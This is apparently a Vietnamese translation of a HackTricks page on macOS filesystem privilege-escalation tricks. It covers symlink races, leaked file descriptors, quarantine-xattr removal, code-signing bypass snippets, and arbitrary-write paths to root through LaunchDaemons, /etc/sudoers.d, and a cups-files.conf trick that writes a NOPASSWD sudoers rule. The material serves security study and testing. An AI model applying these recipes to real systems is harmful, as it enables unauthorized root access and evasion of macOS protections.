# <span class="translation-source-anchor" id="macos-fs-tricks"></span>Thủ thuật FS trên macOS

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>Các tổ hợp quyền POSIX

Đối với **thư mục**, ba bit quyền có ý nghĩa khác với khi áp dụng cho tệp thông thường. `chmod(1)` gọi bit thực thi là “**tìm kiếm**” khi áp dụng cho thư mục:<sup>[[2]](#references)</sup>

> `0100` Đối với tệp, cho phép chủ sở hữu thực thi. Đối với thư mục, cho phép chủ sở hữu **tìm kiếm** trong thư mục.

- **đọc** - bạn có thể **liệt kê** các mục trong thư mục (liệt kê tên).
- **ghi** - bạn có thể **tạo, đổi tên và xóa các mục** trong thư mục. Lưu ý đây là thuộc tính của thư mục *chứa* , không phải của tệp: bạn có thể xóa một tệp mà mình không thể đọc hoặc ghi, miễn là bạn có quyền ghi vào thư mục cha của nó.
  - Để xóa một **thư mục con** , thư mục đó phải trống; điều này đòi hỏi bạn có đủ quyền để xóa mọi thứ bên trong.
  - Nếu thư mục có **sticky bit** (`S_ISVTX`, như `/tmp`) thì quyền này bị hạn chế — POSIX quy định rằng khi đó một tiến trình chỉ có thể xóa hoặc đổi tên tệp trong thư mục nếu nó sở hữu tệp, sở hữu thư mục hoặc có quyền thích hợp.<sup>[[1]](#references)</sup>
- **thực thi / tìm kiếm** - bạn được **phép duyệt qua** thư mục. Việc phân giải tên đường dẫn định vị từng thành phần “trong thư mục được thành phần đứng trước nó chỉ định”, vì vậy **mất quyền tìm kiếm trên bất kỳ thành phần nào trong tiền tố đường dẫn sẽ khiến mọi thứ bên dưới không thể truy cập bằng đường dẫn**, ngay cả khi bản thân tệp cuối cùng cho phép mọi người đọc.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>Các tổ hợp nguy hiểm

**Cách ghi đè một tệp/thư mục thuộc sở hữu của root**, nhưng:

- **Chủ sở hữu thư mục** cha ở đâu đó trong đường dẫn là người dùng này
- **Chủ sở hữu thư mục** cha ở đâu đó trong đường dẫn là **nhóm người dùng** có **quyền ghi**
- Một **nhóm** người dùng có quyền **ghi** vào **tệp**

Với bất kỳ tổ hợp nào ở trên, kẻ tấn công có thể **đưa** một **liên kết tượng trưng/liên kết cứng** vào đường dẫn dự kiến để có được khả năng ghi tùy ý với đặc quyền cao.

### <span class="translation-source-anchor" id="folder-root-rx-special-case"></span>Trường hợp đặc biệt: thư mục root có R+X

Điều này suy ra trực tiếp từ quy tắc phân giải tên đường dẫn ở trên. Nếu một **thư mục chỉ cấp R+X cho root**, mọi người khác không thể truy cập các tệp bên trong *bằng đường dẫn* — nhưng **các bit quyền riêng của tệp vẫn có thể rộng rãi**. Thư mục là rào cản duy nhất.

Vì vậy, bất kỳ cơ chế nào cho phép đưa tệp **ra khỏi thư mục đó** — một tiến trình có đặc quyền **di chuyển/đổi tên/sao chép** một đường dẫn do kẻ tấn công chọn đến một vị trí mà bạn *có thể* duyệt qua — sẽ cho phép đọc tùy ý mà không cần vượt qua quyền truy cập riêng của tệp:

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

Hãy tìm các công cụ di chuyển tệp có đặc quyền (trình cài đặt, trình xoay vòng nhật ký, trình thu thập dữ liệu sự cố/chẩn đoán, tính năng sao lưu và “xuất”) chấp nhận đường dẫn nguồn do người dùng có ít đặc quyền hơn cung cấp.

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>Liên kết tượng trưng / Liên kết cứng

### <span class="translation-source-anchor" id="permissive-filefolder"></span>Tệp/thư mục có quyền rộng rãi

Nếu một tiến trình có đặc quyền đang ghi dữ liệu vào **tệp** có thể bị **kiểm soát** bởi một **người dùng có ít đặc quyền hơn**, hoặc có thể đã được **tạo từ trước** bởi người dùng có ít đặc quyền hơn. Người dùng chỉ cần **trỏ nó đến một tệp khác** bằng liên kết tượng trưng hoặc liên kết cứng, rồi tiến trình có đặc quyền sẽ ghi vào tệp đó.

Kiểm tra các mục khác xem kẻ tấn công có thể **lợi dụng khả năng ghi tùy ý để nâng quyền** hay không.

### <span class="translation-source-anchor" id="open-o_nofollow"></span>Mở `O_NOFOLLOW`

Theo [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html): *"Nếu dùng `O_NOFOLLOW` trong mặt nạ và tệp đích truyền cho `open()` là liên kết tượng trưng thì `open()` sẽ thất bại."* Chỉ thành phần **cuối cùng** được kiểm tra — mọi thành phần **trung gian** vẫn được phân giải và đi theo liên kết. Vì vậy, nhà phát triển đã "bảo vệ" thao tác ghi bằng `O_NOFOLLOW` vẫn có thể bị tấn công nếu kẻ tấn công đặt một liên kết tượng trưng trong bất kỳ **thư mục cha** nào của đường dẫn đích.<sup>[[3]](#references)</sup>

Cùng trang hướng dẫn đó ghi lại các cờ thực sự khắc phục lỗ hổng này:<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *"nếu ... bất kỳ thành phần nào của đường dẫn truyền cho `open()` là liên kết tượng trưng thì `open()` sẽ thất bại."*
- **`O_RESOLVE_BENEATH`** — *"nếu ... việc phân giải đường dẫn đã chỉ định thoát khỏi thư mục gắn với fd thì `openat()` sẽ thất bại."*

Nếu không, các cách còn lại để ngăn việc thay đổi liên kết tượng trưng giữa chừng đường dẫn là dùng `openat()` tương đối với một FD thư mục mà bạn đã xác thực, hoặc dùng `realpath()` rồi xác thực lại.

## .fileloc

Các tệp có phần mở rộng **`.fileloc`** có thể trỏ đến ứng dụng hoặc tệp nhị phân khác, vì vậy khi mở chúng, ứng dụng/tệp nhị phân đó sẽ được thực thi.\
Ví dụ:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="file-descriptors"></span>Bộ mô tả tệp

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>Rò rỉ FD (không có `O_CLOEXEC`)

Nếu lệnh gọi `open` không có cờ `O_CLOEXEC`, bộ mô tả tệp sẽ được tiến trình con kế thừa. Do đó, nếu một tiến trình có đặc quyền mở một tệp đặc quyền rồi thực thi một tiến trình do kẻ tấn công kiểm soát, kẻ tấn công sẽ **kế thừa FD trỏ đến tệp đặc quyền**.

Ví dụ kinh điển là **LPE `DYLD_PRINT_TO_FILE` trên OS X 10.10** ([SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)):<sup>[[4]](#references)</sup>

- `dyld` vẫn xử lý `DYLD_PRINT_TO_FILE=/path` ngay cả trong **các tệp nhị phân bị hạn chế (suid root)**, vì biến cụ thể đó được phân tích bên ngoài `processDyldEnvironmentVariable()`.
- Nó thực hiện `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)`, do đó **tạo một tệp thuộc sở hữu của root tại một đường dẫn tùy ý**.
- FD này **không bao giờ được đóng và không có cờ close-on-exec**, nên mọi tiến trình con của tệp nhị phân suid đều kế thừa một **FD có quyền ghi vào tệp thuộc sở hữu của root**.
- Chẳng hạn, chạy `DYLD_PRINT_TO_FILE=/etc/target suid_binary`, rồi đọc số FD được kế thừa trong tiến trình con, sẽ cho phép ghi tùy ý vào tệp thuộc sở hữu của root; thậm chí `fcntl(fd, F_SETFL, 0)` còn xóa `O_APPEND` để cho phép ghi đè thay vì ghi nối tiếp.

Mô hình tương tự xuất hiện bất cứ khi nào một tiến trình có đặc quyền mở tệp **trước khi** thực thi `exec` một thứ do bạn kiểm soát (công cụ trợ giúp, trình chỉnh sửa kiểu `crontab` được gọi qua `$EDITOR`, tệp nhật ký/gỡ lỗi được mở từ đường dẫn trong biến môi trường...). Liệt kê các FD bạn đã kế thừa bằng lệnh:

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

Bất kỳ FD nào lớn hơn `2` trỏ đến một tệp mà bạn không thể tự mở đều là một cơ chế ghi tùy ý (hoặc đọc tùy ý).

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>Tránh các thủ thuật dùng xattr quarantine

### <span class="translation-source-anchor" id="remove-it"></span>Gỡ bỏ nó

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>Cờ uchg / uchange / uimmutable

Nếu tệp/thư mục có thuộc tính bất biến này thì sẽ không thể thêm xattr vào đó

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>Hệ thống tệp không hỗ trợ xattr

Không phải hệ thống tệp nào macOS có thể gắn kết cũng lưu trữ **thuộc tính mở rộng** theo cách gốc. HFS+ và APFS có; **FAT32, exFAT và hầu hết các kết nối NFS thì không** — macOS mô phỏng chúng bằng cách ghi một tệp phụ **AppleDouble** có tên `._<filename>` ([The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)).<sup>[[5]](#references)</sup>

Điều này quan trọng đối với cơ chế cách ly, vì xattr chỉ tồn tại nếu có thể thực sự ghi **và đọc lại** từ cùng một ổ đĩa:

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

Nếu sau đó ổ đĩa được đọc theo đường dẫn bỏ qua tệp đi kèm `._` (hoặc tệp đi kèm bị gỡ bỏ/xóa), tệp sẽ đến nơi **mà không có cờ cách ly** — và một `.app` không bị cách ly là đủ để thoát khỏi App Sandbox, như đã đề cập trong [Gỡ lỗi và vượt qua macOS Sandbox](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute).

### <span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>Hành vi cách ly của ACL writeextattr và AppleDouble

Để xem ví dụ ACL `writeextattr`, cơ chế AppleDouble `com.apple.acl.text` và các bước tạo cũng như xác thực tệp phụ, hãy xem [Tái hiện cách vượt qua cơ chế cách ly AppleDouble/ACL](macos-appledouble-acl-quarantine-bypass.md).

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>Vượt qua các bước kiểm tra chữ ký

### <span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>Vượt qua bước kiểm tra tệp nhị phân nền tảng

Một số bước kiểm tra bảo mật xác định liệu tệp nhị phân có phải là **tệp nhị phân nền tảng** hay không, chẳng hạn để cho phép kết nối với dịch vụ XPC. Tuy nhiên, như được trình bày trong một bài viết về cách vượt qua tại https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/, có thể vượt qua bước kiểm tra này bằng cách lấy một tệp nhị phân nền tảng (như /bin/ls) rồi đưa mã khai thác vào thông qua dyld bằng một biến môi trường biến `DYLD_INSERT_LIBRARIES`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>Vượt qua các cờ `CS_REQUIRE_LV` và `CS_FORCED_LV`

Một tệp nhị phân đang thực thi có thể sửa đổi các cờ của chính nó để vượt qua bước kiểm tra bằng đoạn mã như sau:<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>Vượt qua chữ ký mã

Các gói chứa tệp **`_CodeSignature/CodeResources`** , trong đó có **hàm băm** của từng **tệp** trong **gói**. Lưu ý rằng hàm băm của CodeResources cũng được **nhúng trong tệp thực thi**, vì vậy chúng ta cũng không thể sửa đổi nó.

Tuy nhiên, có một số tệp sẽ không bị kiểm tra chữ ký; chúng có khóa omit trong plist, chẳng hạn như:

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

Có thể tính chữ ký của một tài nguyên từ CLI bằng lệnh:

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>Gắn kết các tệp DMG

Người dùng có thể gắn kết một tệp DMG tùy chỉnh, kể cả đè lên một số thư mục hiện có. Sau đây là cách tạo một gói DMG tùy chỉnh với nội dung tùy ý:

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

Thông thường, macOS gắn kết ổ đĩa bằng cách giao tiếp với dịch vụ Mach `com.apple.DiskArbitrarion.diskarbitrariond` (do `/usr/libexec/diskarbitrationd` cung cấp). Nếu thêm tham số `-d` vào tệp plist LaunchDaemons rồi khởi động lại, nhật ký sẽ được lưu trong `/var/log/diskarbitrationd.log`.\
Tuy nhiên, có thể dùng các công cụ như `hdik` và `hdiutil` để giao tiếp trực tiếp với kext `com.apple.driver.DiskImages`.

## <span class="translation-source-anchor" id="arbitrary-writes"></span>Ghi dữ liệu tùy ý

### <span class="translation-source-anchor" id="periodic-sh-scripts"></span>Các tập lệnh shell chạy định kỳ

Nếu tập lệnh của bạn có thể được diễn giải như một **tập lệnh shell** , bạn có thể ghi đè tập lệnh shell **`/etc/periodic/daily/999.local`** , tập lệnh này sẽ được kích hoạt mỗi ngày.

Bạn có thể **giả lập** việc thực thi tập lệnh này bằng lệnh: **`sudo periodic daily`**

### <span class="translation-source-anchor" id="daemons"></span>Daemon

Tạo một **LaunchDaemon** tùy ý, chẳng hạn **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`** , với tệp plist thực thi một tập lệnh tùy ý, chẳng hạn như:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

Chỉ cần tạo tập lệnh `/Applications/Scripts/privesc.sh` chứa các **lệnh** bạn muốn chạy với quyền root.

### <span class="translation-source-anchor" id="sudoers-file"></span>Tệp Sudoers

Nếu có quyền **ghi tùy ý**, bạn có thể tạo một tệp trong thư mục **`/etc/sudoers.d/`** để cấp cho mình đặc quyền **sudo** .

### <span class="translation-source-anchor" id="path-files"></span>Tệp PATH

Tệp **`/etc/paths`** là một trong những nơi chính dùng để thiết lập biến môi trường PATH. Bạn cần quyền root để ghi đè tệp này, nhưng nếu một tập lệnh từ **tiến trình có đặc quyền** đang thực thi **lệnh không kèm đường dẫn đầy đủ**, bạn có thể **chiếm quyền điều khiển** bằng cách sửa đổi tệp này.

Bạn cũng có thể ghi tệp vào **`/etc/paths.d`** để thêm thư mục mới vào biến môi trường `PATH`.

### cups-files.conf

Kỹ thuật này đã được sử dụng trong [bài viết này](https://www.kandji.io/blog/macos-audit-story-part1).<sup>[[8]](#references)</sup>

Tạo tệp `/etc/cups/cups-files.conf` với nội dung sau:

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

Thao tác này sẽ tạo tệp `/etc/sudoers.d/lpe` với quyền 777. Phần ký tự rác ở cuối dùng để kích hoạt việc tạo nhật ký lỗi.

Sau đó, ghi cấu hình cần thiết để nâng cao đặc quyền vào `/etc/sudoers.d/lpe`, chẳng hạn như `%staff ALL=(ALL) NOPASSWD:ALL`.

Sau đó, sửa đổi lại tệp `/etc/cups/cups-files.conf`, đặt `LogFilePerm 700` để tệp sudoers mới có hiệu lực bằng cách gọi `cupsctl`.

### <span class="translation-source-anchor" id="sandbox-escape"></span>Thoát khỏi Sandbox

Có thể thoát khỏi sandbox của macOS bằng cách ghi tùy ý vào hệ thống tệp. Để xem một số ví dụ, hãy tham khảo trang [Tự khởi động macOS](../../../../macos-auto-start-locations.md); một cách phổ biến là ghi tệp tùy chọn Terminal vào `~/Library/Preferences/com.apple.Terminal.plist` để thực thi lệnh khi khởi động, rồi gọi tệp đó bằng `open`.

## <span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>Tạo các tệp có thể ghi với tư cách người dùng khác

Một kỹ thuật leo thang đặc quyền rất phổ biến là khiến **một tiến trình có đặc quyền tạo tệp cho bạn** trong thư mục do bạn kiểm soát, rồi giữ **quyền ghi** đối với tệp đó. Cần có hai yếu tố:

1. Một thư mục thuộc quyền sở hữu của bạn (hoặc nơi bạn có thể thiết lập **ACL có thể kế thừa**), để mọi thứ được tạo bên trong đều kế thừa quyền của bạn.
2. Một tiến trình đặc quyền/`suid` có thể được chỉ định **nơi** tạo tệp — thường thông qua biến môi trường gỡ lỗi/ghi nhật ký, tệp cấu hình hoặc API XPC của một trình trợ giúp.

Phần **ACL có thể kế thừa** là yếu tố giúp bạn có thể ghi vào tệp đã tạo dù tệp thuộc sở hữu của người dùng khác. Các cờ kế thừa `file_inherit` / `directory_inherit` được mô tả trong [`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html):<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

Giờ đây, mọi tệp mà tiến trình có đặc quyền tạo bên trong `$DIRNAME` đều **có thể được bạn ghi**. Nếu thư mục đó cũng là nơi sau này được **thực thi với quyền root** (`/etc/periodic/*`, `/etc/cron.d`, `/etc/sudoers.d`, thư mục LaunchDaemon...), đây là cách leo thang trực tiếp lên root. Xem các phần [Tệp Sudoers](#sudoers-file) và [cups-files.conf](#cups-filesconf) ở trên để biết cần ghi gì sau khi có được tệp.

Để xem ví dụ đầy đủ về chuỗi "biến môi trường khiến tiến trình root tạo tệp và FD bị lộ cho bạn", hãy xem phần [Làm rò rỉ FD (không có `O_CLOEXEC`)](#leak-fd-no-o_cloexec) ở trên.

## <span class="translation-source-anchor" id="posix-shared-memory"></span>Bộ nhớ chia sẻ POSIX

**Bộ nhớ chia sẻ POSIX** cho phép các tiến trình trong hệ điều hành tương thích POSIX truy cập một vùng bộ nhớ chung, giúp giao tiếp nhanh hơn so với các phương thức giao tiếp liên tiến trình khác. Cách này bao gồm việc tạo hoặc mở một đối tượng bộ nhớ chia sẻ bằng `shm_open()`, đặt kích thước bằng `ftruncate()` và ánh xạ đối tượng vào không gian địa chỉ của tiến trình bằng `mmap()`. Sau đó, các tiến trình có thể đọc trực tiếp từ và ghi trực tiếp vào vùng bộ nhớ này. Để quản lý quyền truy cập đồng thời và ngăn ngừa hỏng dữ liệu, người ta thường dùng các cơ chế đồng bộ hóa như mutex hoặc semaphore. Cuối cùng, các tiến trình hủy ánh xạ và đóng bộ nhớ chia sẻ bằng `munmap()` và `close()`, đồng thời có thể xóa đối tượng bộ nhớ bằng `shm_unlink()`. Hệ thống này đặc biệt hiệu quả cho IPC nhanh và hiệu suất cao trong môi trường có nhiều tiến trình cần truy cập nhanh vào dữ liệu chia sẻ.

<details>

<summary>Ví dụ mã của bên tạo</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>Ví dụ mã của bên nhận</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>Bộ mô tả tệp được bảo vệ của macOS

**Bộ mô tả tệp được bảo vệ của macOSC** là một tính năng bảo mật được giới thiệu trong macOS nhằm tăng cường tính an toàn và độ tin cậy của **các thao tác trên bộ mô tả tệp** trong ứng dụng người dùng. Các bộ mô tả tệp được bảo vệ này cho phép gắn những hạn chế hoặc "vùng bảo vệ" cụ thể với bộ mô tả tệp; các hạn chế này được kernel thực thi.

Tính năng này đặc biệt hữu ích trong việc ngăn chặn một số loại lỗ hổng bảo mật, chẳng hạn như **truy cập tệp trái phép** hoặc **điều kiện tranh chấp**. Các lỗ hổng này xảy ra khi, chẳng hạn, một luồng đang truy cập một mô tả tệp và tạo điều kiện cho **một luồng dễ bị tấn công khác truy cập vào đó** , hoặc khi một bộ mô tả tệp được **kế thừa** bởi một tiến trình con dễ bị tấn công. Một số hàm liên quan đến chức năng này là:

- `guarded_open_np`: Mở một bộ mô tả tệp kèm vùng bảo vệ
- `guarded_close_np`: Đóng bộ mô tả tệp đó
- `change_fdguard_np`: Thay đổi cờ bảo vệ trên một bộ mô tả (kể cả gỡ bỏ cơ chế bảo vệ)

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [POSIX.1-2024 — Định nghĩa cơ sở, Ch. 4 (Quyền truy cập tệp, Bảo vệ thư mục, Phân giải tên đường dẫn)](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [Trang man `chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) (bit tìm kiếm/thực thi thư mục, cờ kế thừa ACL)
- [3] [Trang man `open(2)`](https://keith.github.io/xcode-man-pages/open.2.html) (`O_NOFOLLOW`, `O_NOFOLLOW_ANY`, `O_RESOLVE_BENEATH`)
- [4] [SektionEins - DYLD_PRINT_TO_FILE trên OS X 10.10: Leo thang đặc quyền cục bộ](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html) (FD bị rò rỉ mà không có cờ close-on-exec)
- [5] [The Eclectic Light Company - Những hệ thống tệp và dịch vụ đám mây nào giữ lại thuộc tính mở rộng?](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) - Kỷ nguyên mới của các lỗ hổng thoát khỏi sandbox macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji - Khám phá các lỗ hổng của Apple: Câu chuyện kiểm tra diskarbitrationd và storagekitd, Phần 1](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
